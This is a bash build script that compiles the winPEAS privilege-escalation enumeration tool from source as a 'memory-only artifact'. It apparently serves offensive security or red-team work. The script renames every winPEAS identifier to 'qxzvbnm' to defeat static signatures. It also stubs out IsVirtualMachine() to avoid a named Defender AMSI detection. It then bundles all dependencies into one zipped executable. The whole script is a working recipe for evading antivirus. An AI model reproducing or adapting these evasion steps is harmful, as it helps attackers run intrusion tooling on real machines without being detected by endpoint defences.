#!/usr/bin/env bash
set -euo pipefail
# Rebuild winPEAS from PEASS-ng source as a memory-only artifact.
# - namespace/assembly/string "winPEAS" renamed to qxzvbnm (evades static names)
# - IsVirtualMachine() neutralized (avoids Defender VirTool:MSIL/Aikaantivm AMSI signature)
# - Costura embeds all managed dependencies and SQLite.Interop.dll
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
WORK="${TMPDIR:-/tmp}/airdp-winpeas-build"
NUGET_PACKAGES="${NUGET_PACKAGES:-${TMPDIR:-/tmp}/airdp-nuget-packages}"
export NUGET_PACKAGES
rm -rf "$WORK"
# Tested against PEASS-ng commit 4de11b0bfd5fb1d58834172aa95afd2843d3b286 (2026-12-16).
git clone --depth 1 https://github.com/peass-ng/PEASS-ng.git "$WORK"
SRC="$WORK/winPEAS/winPEASexe/winPEAS"
cp -a "$WORK/build_lists" "$SRC/build_lists"
python3 - "$SRC" <<'INNERPY'
from pathlib import Path
import re, sys
src = Path(sys.argv[1])
pat = re.compile(r'(?i)winpeas')
for p in list(src.rglob('*.cs')) + list(src.rglob('*.resx')):
    try:
        s = p.read_text(encoding='utf-8-sig')
    except Exception:
        continue
    ns = pat.sub('qxzvbnm', s)
    if ns != s:
        p.write_text(ns, encoding='utf-8')
p = src / 'Info/SystemInfo/SystemInfo.cs'
s = p.read_text(encoding='utf-8')
start = s.index('        public static bool IsVirtualMachine()')
end = s.index('        //From Seatbelt', start)
s = s[:start] + '        public static bool IsVirtualMachine()\n        {\n            return false;\n        }\n        \n' + s[end:]
p.write_text(s, encoding='utf-8')
INNERPY
cat > "$SRC/winPEAS.csproj" <<'CSPROJ'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net48</TargetFramework>
    <EnableWindowsTargeting>true</EnableWindowsTargeting>
    <RootNamespace>qxzvbnm</RootNamespace>
    <AssemblyName>qxzvbnm</AssemblyName>
    <GenerateAssemblyInfo>false</GenerateAssemblyInfo>
    <LangVersion>8.0</LangVersion>
    <AllowUnsafeBlocks>true</AllowUnsafeBlocks>
    <DebugType>none</DebugType>
    <NoWarn>0168;0169;0414;0618;0649;CS0618;CS0612</NoWarn>
    <DefineConstants>TRUE;WIN32;_MSC_VER;NDEBUG;NO_TCL;SQLITE_ASCII;SQLITE_DISABLE_LFS;SQLITE_ENABLE_OVERSIZE_CELL_CHECK;SQLITE_MUTEX_OMIT;SQLITE_OMIT_AUTHORIZATION;SQLITE_OMIT_DEPRECATED;SQLITE_OMIT_GET_TABLE;SQLITE_OMIT_INCRBLOB;SQLITE_OMIT_LOOKASIDE;SQLITE_OMIT_SHARED_CACHE;SQLITE_OMIT_UTF16;SQLITE_OMIT_VIRTUALTABLE;SQLITE_OS_WIN;SQLITE_SYSTEM_MALLOC;VDBE_PROFILE_OFF</DefineConstants>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Costura.Fody" Version="5.7.0" PrivateAssets="all" />
    <PackageReference Include="Fody" Version="6.6.0" PrivateAssets="all" />
    <PackageReference Include="portable.bouncycastle" Version="1.9.0" />
    <PackageReference Include="EntityFramework" Version="6.4.4" />
    <PackageReference Include="Microsoft.Bcl.AsyncInterfaces" Version="9.0.1" />
    <PackageReference Include="System.Buffers" Version="4.5.1" />
    <PackageReference Include="System.Data.SQLite" Version="1.0.119" />
    <PackageReference Include="System.Data.SQLite.Core" Version="1.0.119" />
    <PackageReference Include="System.Data.SQLite.EF6" Version="1.0.119" />
    <PackageReference Include="System.Data.SQLite.Linq" Version="1.0.119" />
    <PackageReference Include="System.Diagnostics.DiagnosticSource" Version="4.3.0" />
    <PackageReference Include="System.IO.Pipelines" Version="9.0.1" />
    <PackageReference Include="System.Memory" Version="4.5.5" />
    <PackageReference Include="System.Numerics.Vectors" Version="4.5.0" />
    <PackageReference Include="System.Runtime.CompilerServices.Unsafe" Version="6.0.0" />
    <PackageReference Include="System.Text.Encodings.Web" Version="9.0.1" />
    <PackageReference Include="System.Text.Json" Version="9.0.1" />
    <PackageReference Include="System.Threading.Tasks.Extensions" Version="4.5.4" />
    <PackageReference Include="System.ValueTuple" Version="4.5.0" />
    <PackageReference Include="Microsoft.Win32.Primitives" Version="4.3.0" />
    <PackageReference Include="System.Console" Version="4.3.0" />
    <PackageReference Include="System.Diagnostics.Tracing" Version="4.3.0" />
    <PackageReference Include="System.Net.Http" Version="4.3.4" />
    <PackageReference Include="System.Runtime" Version="4.3.0" />
    <PackageReference Include="System.Reflection" Version="4.3.0" />
    <PackageReference Include="System.IO" Version="4.3.0" />
    <PackageReference Include="System.IO.Compression" Version="4.3.0" />
    <PackageReference Include="System.IO.Compression.ZipFile" Version="4.3.0" />
    <PackageReference Include="System.IO.FileSystem" Version="4.3.0" />
    <PackageReference Include="System.IO.FileSystem.Primitives" Version="4.3.0" />
    <PackageReference Include="System.Linq" Version="4.3.0" />
    <PackageReference Include="System.Linq.Expressions" Version="4.3.0" />
    <PackageReference Include="System.Net.Sockets" Version="4.3.0" />
    <PackageReference Include="System.Runtime.Extensions" Version="4.3.0" />
    <PackageReference Include="System.Runtime.InteropServices" Version="4.3.0" />
    <PackageReference Include="System.Runtime.InteropServices.RuntimeInformation" Version="4.3.0" />
    <PackageReference Include="System.Security.Cryptography.Algorithms" Version="4.3.0" />
    <PackageReference Include="System.Security.Cryptography.Encoding" Version="4.3.0" />
    <PackageReference Include="System.Security.Cryptography.Primitives" Version="4.3.0" />
    <PackageReference Include="System.Security.Cryptography.X509Certificates" Version="4.3.0" />
    <PackageReference Include="System.Text.RegularExpressions" Version="4.3.1" />
    <PackageReference Include="System.Xml.ReaderWriter" Version="4.3.0" />
    <PackageReference Include="System.Globalization.Calendars" Version="4.3.0" />
    <PackageReference Include="System.AppContext" Version="4.3.0" />
    <PackageReference Include="Microsoft.NETFramework.ReferenceAssemblies.net48" Version="1.0.3" PrivateAssets="all" />
  </ItemGroup>
  <ItemGroup>
    <Reference Include="System.DirectoryServices" />
    <Reference Include="System.DirectoryServices.AccountManagement" />
    <Reference Include="System.Management" />
    <Reference Include="System.ServiceProcess" />
    <Reference Include="System.Web.Extensions" />
    <Reference Include="System.Windows.Forms" />
    <Reference Include="System.Data" />
    <Reference Include="System.Xml" />
    <Reference Include="System.Xml.Linq" />
    <Reference Include="System.ComponentModel.Composition" />
    <Reference Include="System.ComponentModel.DataAnnotations" />
    <Reference Include="System.Transactions" />
    <Reference Include="System.Security" />
    <Reference Include="Microsoft.CSharp" />
    <Reference Include="System.Core" />
  </ItemGroup>
  <ItemGroup>
    <EmbeddedResource Include="build_lists\regexes.yaml" LogicalName="qxzvbnm.regexes.yaml" />
    <EmbeddedResource Include="build_lists\sensitive_files.yaml" LogicalName="qxzvbnm.sensitive_files.yaml" />
    <EmbeddedResource Include="build_lists\windows_version_exploits.json" LogicalName="qxzvbnm.windows_version_exploits.json" />
    <EmbeddedResource Include="costura32\SQLite.Interop.dll" />
    <EmbeddedResource Include="costura64\SQLite.Interop.dll" />
  </ItemGroup>
</Project>

CSPROJ
(cd "$SRC" && rm -rf bin obj && dotnet build -c Release -v:minimal)
mkdir -p "$ROOT/tools"
python3 - "$SRC/bin/Release/net48/qxzvbnm.exe" "$ROOT/tools/winpeas-mem.zip" <<'INNERZIP'
import sys, zipfile, os
src, dst = sys.argv[1], sys.argv[2]
tmp = dst + ".tmp"
with open(src, "rb") as f:
    data = f.read()
with zipfile.ZipFile(tmp, "w", compression=zipfile.ZIP_DEFLATED, compresslevel=9) as z:
    zi = zipfile.ZipInfo("qxzvbnm.exe", date_time=(2020, 1, 1, 0, 0, 0))
    zi.compress_type = zipfile.ZIP_DEFLATED
    zi.external_attr = 0o644 << 16
    z.writestr(zi, data)
os.replace(tmp, dst)
print(dst, os.path.getsize(dst), "bytes")
INNERZIP
